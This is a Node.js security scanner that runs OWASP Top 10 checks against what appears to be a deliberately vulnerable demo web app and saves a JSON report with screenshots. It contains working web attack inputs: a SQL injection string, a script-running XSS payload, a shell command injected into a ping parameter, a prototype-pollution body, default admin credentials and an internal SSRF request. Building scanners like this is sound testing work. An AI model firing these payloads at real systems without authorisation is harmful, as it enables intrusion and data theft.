const fs = require("fs");
const path = require("path");

const TARGET_URL = process.env.TARGET_URL || "http://localhost:3000";
const REPORTS_DIR = path.resolve(process.cwd(), "reports");
const SCREENSHOTS_DIR = path.join(REPORTS_DIR, "screenshots");

fs.mkdirSync(SCREENSHOTS_DIR, { recursive: true });

async function requestJson(url, options = {}) {
  const res = await fetch(url, options);
  const text = await res.text();
  let json = null;
  try {
    json = JSON.parse(text);
  } catch (_) {}
  return { status: res.status, headers: Object.fromEntries(res.headers.entries()), text, json };
}

async function runDast() {
  let chromium;
  let browser = null;
  let page = null;

  try {
    ({ chromium } = require("playwright"));
    browser = await chromium.launch({ headless: true });
    const context = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    page = await context.newPage();
  } catch (err) {
    console.warn("Playwright browser unavailable, screenshots will be skipped:", err.message);
  }

  const findings = [];
  const startedAt = new Date().toISOString();

  async function capture(filename, url) {
    if (!page) return null;
    try {
      await page.goto(url, { waitUntil: "networkidle", timeout: 10000 });
      const filePath = path.join(SCREENSHOTS_DIR, filename);
      await page.screenshot({ path: filePath, fullPage: true });
      return `screenshots/${filename}`;
    } catch (err) {
      console.warn(`Failed to capture screenshot ${filename}:`, err.message);
      return null;
    }
  }

  // 1. A01:2021 - Broken Access Control (IDOR)
  {
    const url = `${TARGET_URL}/profile?id=1`;
    const res = await requestJson(url);
    const vulnerable = res.status === 200 && res.text.includes("123-45-6789") && res.text.includes("Secret Note");
    const screenshot = vulnerable ? await capture("a01-idor-admin-profile.png", url) : null;
    findings.push({
      id: "DAST-A01",
      owasp: "A01:2021 - Broken Access Control",
      title: "Insecure Direct Object Reference (IDOR) on /profile",
      severity: "High",
      endpoint: "GET /profile?id=1",
      vulnerable,
      evidence: vulnerable ? "Unauthenticated request exposed admin SSN and secretNote." : "Not vulnerable",
      screenshot,
    });
  }

  // 2. A02:2021 - Cryptographic Failures
  {
    const url = `${TARGET_URL}/api/users`;
    const res = await requestJson(url);
    const vulnerable = res.status === 200 && res.json && res.json.hashAlgorithm === "MD5" && Boolean(res.json.jwtSecret);
    const screenshot = vulnerable ? await capture("a02-crypto-exposed-hashes.png", url) : null;
    findings.push({
      id: "DAST-A02",
      owasp: "A02:2021 - Cryptographic Failures",
      title: "Weak MD5 Hashing & Hardcoded Secret Exposure",
      severity: "High",
      endpoint: "GET /api/users",
      vulnerable,
      evidence: vulnerable ? `Exposed MD5 hashes for ${res.json.users.length} users and jwtSecret.` : "Not vulnerable",
      screenshot,
    });
  }

  // 3. A03:2021 - Injection (SQL Injection)
  {
    const payload = "' OR '1'='1";
    const url = `${TARGET_URL}/users/search?q=${encodeURIComponent(payload)}`;
    const res = await requestJson(url, { headers: { Accept: "application/json" } });
    const vulnerable = res.status === 200 && res.json && res.json.count >= 3;
    const screenshot = vulnerable ? await capture("a03-sqli-user-dump.png", url) : null;
    findings.push({
      id: "DAST-A03-SQLI",
      owasp: "A03:2021 - Injection",
      title: "SQL Injection in User Search",
      severity: "Critical",
      endpoint: "GET /users/search?q=' OR '1'='1",
      vulnerable,
      evidence: vulnerable ? `SQLi payload dumped ${res.json.count} user records.` : "Not vulnerable",
      screenshot,
    });
  }

  // 4. A03:2021 - Injection (Reflected XSS)
  {
    const xssPayload = `<img src=x onerror="document.body.setAttribute('data-xss','executed');var d=document.createElement('div');d.style='color:#b91c1c;background:#fee2e2;padding:12px;border:2px solid #dc2626;margin-top:12px;font-weight:bold';d.textContent='DAST PROOF: Reflected XSS Executed in DOM';document.getElementById('preview-output').appendChild(d);">`;
    const url = `${TARGET_URL}/preview?md=${encodeURIComponent(xssPayload)}`;
    let vulnerable = false;
    let screenshot = null;

    if (page) {
      await page.goto(url, { waitUntil: "networkidle", timeout: 10000 });
      const attr = await page.evaluate(() => document.body.getAttribute("data-xss"));
      vulnerable = attr === "executed";
      if (vulnerable) {
        const filePath = path.join(SCREENSHOTS_DIR, "a03-xss-markdown-preview.png");
        await page.screenshot({ path: filePath, fullPage: true });
        screenshot = "screenshots/a03-xss-markdown-preview.png";
      }
    } else {
      const res = await requestJson(url);
      vulnerable = res.status === 200 && res.text.includes("onerror=");
    }

    findings.push({
      id: "DAST-A03-XSS",
      owasp: "A03:2021 - Injection",
      title: "Reflected XSS via Unsafe Markdown Rendering",
      severity: "High",
      endpoint: "GET /preview?md=...",
      vulnerable,
      evidence: vulnerable ? "Injected HTML/JS executed in browser DOM via marked()." : "Not vulnerable",
      screenshot,
    });
  }

  // 5. A03:2021 - Injection (Command Injection)
  {
    const marker = "DAST_CMD_INJECTION_CONFIRMED";
    const sep = process.platform === "win32" ? "&" : ";";
    const url = `${TARGET_URL}/ping?host=${encodeURIComponent(`127.0.0.1 ${sep} echo ${marker}`)}`;
    const res = await requestJson(url);
    const vulnerable = res.status === 200 && res.text.includes(marker);
    const screenshot = vulnerable ? await capture("a03-command-injection.png", url) : null;
    findings.push({
      id: "DAST-A03-CMDI",
      owasp: "A03:2021 - Injection",
      title: "OS Command Injection in Ping Endpoint",
      severity: "Critical",
      endpoint: `GET /ping?host=127.0.0.1 ${sep} echo ...`,
      vulnerable,
      evidence: vulnerable ? `Injected command output "${marker}" observed in response.` : "Not vulnerable",
      screenshot,
    });
  }

  // 6. A04:2021 - Insecure Design
  {
    const res = await requestJson(`${TARGET_URL}/api/transfer`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ fromId: 2, toId: 3, amount: -500 }),
    });
    const vulnerable = res.status === 200 && res.json && res.json.senderBalance > 1500;
    findings.push({
      id: "DAST-A04",
      owasp: "A04:2021 - Insecure Design",
      title: "Business Logic Flaw: Negative Amount Transfer",
      severity: "Medium",
      endpoint: "POST /api/transfer",
      vulnerable,
      evidence: vulnerable ? `Negative transfer accepted; sender balance increased to ${res.json.senderBalance}.` : "Not vulnerable",
      screenshot: null,
    });
  }

  // 7. A05:2021 - Security Misconfiguration
  {
    const homeRes = await requestJson(`${TARGET_URL}/`);
    const missingHeaders = ["content-security-policy", "x-frame-options", "x-content-type-options"].filter(
      (h) => !homeRes.headers[h]
    );
    const debugUrl = `${TARGET_URL}/debug/error`;
    const debugRes = await requestJson(debugUrl);
    const leaksStack = debugRes.status === 500 && debugRes.text.includes("demo-hardcoded-secret-do-not-use");
    const vulnerable = missingHeaders.length > 0 || leaksStack;
    const screenshot = leaksStack ? await capture("a05-security-misconfig-stacktrace.png", debugUrl) : null;
    findings.push({
      id: "DAST-A05",
      owasp: "A05:2021 - Security Misconfiguration",
      title: "Missing Security Headers & Verbose Stack Trace Disclosure",
      severity: "Medium",
      endpoint: "GET /debug/error",
      vulnerable,
      evidence: `Missing headers: [${missingHeaders.join(", ")}]; Stack trace leaked secret: ${leaksStack}`,
      screenshot,
    });
  }

  // 8. A07:2021 - Identification and Authentication Failures
  {
    const loginRes = await requestJson(`${TARGET_URL}/login`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ username: "admin", password: "admin123" }),
    });
    const statusRes = await requestJson(`${TARGET_URL}/admin/status`, {
      headers: { "x-api-key": "demo-hardcoded-secret-do-not-use" },
    });
    const vulnerable = Boolean(loginRes.json && loginRes.json.token) && statusRes.status === 200;
    findings.push({
      id: "DAST-A07",
      owasp: "A07:2021 - Identification & Authentication Failures",
      title: "Weak Default Credentials & Hardcoded Admin API Key",
      severity: "High",
      endpoint: "POST /login & GET /admin/status",
      vulnerable,
      evidence: vulnerable ? "Logged in with admin/admin123 and accessed /admin/status with hardcoded key." : "Not vulnerable",
      screenshot: null,
    });
  }

  // 9. A08:2021 - Software and Data Integrity Failures
  {
    const deserRes = await requestJson(`${TARGET_URL}/session/load`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ blob: JSON.stringify({ user: "dast-probe" }) }),
    });
    const mergeRes = await requestJson(`${TARGET_URL}/config/merge`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ __proto__: { pollutedByDast: true } }),
    });
    const vulnerable = deserRes.status === 200 && mergeRes.status === 200;
    findings.push({
      id: "DAST-A08",
      owasp: "A08:2021 - Software & Data Integrity Failures",
      title: "Insecure Deserialization (node-serialize) & Prototype Pollution (lodash.merge)",
      severity: "Critical",
      endpoint: "POST /session/load & POST /config/merge",
      vulnerable,
      evidence: vulnerable ? "Endpoints accepted untrusted serialized object and __proto__ merge payload." : "Not vulnerable",
      screenshot: null,
    });
  }

  // 10. A09:2021 - Security Logging and Monitoring Failures
  {
    const res = await requestJson(`${TARGET_URL}/login`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ username: "admin", password: "wrong-password" }),
    });
    const noRateLimit = !res.headers["x-ratelimit-limit"] && !res.headers["retry-after"];
    findings.push({
      id: "DAST-A09",
      owasp: "A09:2021 - Security Logging & Monitoring Failures",
      title: "No Rate Limiting or Security Audit Trail on Failed Logins",
      severity: "Low",
      endpoint: "POST /login",
      vulnerable: noRateLimit,
      evidence: noRateLimit ? "Failed login attempt returned 401 with no rate-limit headers or lockout." : "Protected",
      screenshot: null,
    });
  }

  // 11. A10:2021 - Server-Side Request Forgery (SSRF)
  {
    const ssrfUrl = `${TARGET_URL}/fetch?url=${encodeURIComponent(`${TARGET_URL}/api/users`)}`;
    const res = await requestJson(ssrfUrl);
    const vulnerable = res.status === 200 && res.text.includes("jwtSecret");
    const screenshot = vulnerable ? await capture("a10-ssrf-internal-fetch.png", ssrfUrl) : null;
    findings.push({
      id: "DAST-A10",
      owasp: "A10:2021 - Server-Side Request Forgery (SSRF)",
      title: "Unvalidated URL Fetcher Allows Internal SSRF",
      severity: "High",
      endpoint: "GET /fetch?url=http://127.0.0.1:3000/api/users",
      vulnerable,
      evidence: vulnerable ? "Server fetched internal /api/users endpoint and returned sensitive data." : "Not vulnerable",
      screenshot,
    });
  }

  if (browser) await browser.close();

  const summary = {
    target: TARGET_URL,
    startedAt,
    finishedAt: new Date().toISOString(),
    totalChecks: findings.length,
    vulnerableCount: findings.filter((f) => f.vulnerable).length,
    screenshotsCaptured: findings.filter((f) => Boolean(f.screenshot)).length,
  };

  const report = { summary, findings };
  fs.writeFileSync(path.join(REPORTS_DIR, "dast-report.json"), JSON.stringify(report, null, 2));
  console.log(`DAST scan complete: ${summary.vulnerableCount}/${summary.totalChecks} checks vulnerable, ${summary.screenshotsCaptured} screenshots saved.`);
}

runDast().catch((err) => {
  console.error("DAST scanner failed:", err);
  process.exit(1);
});
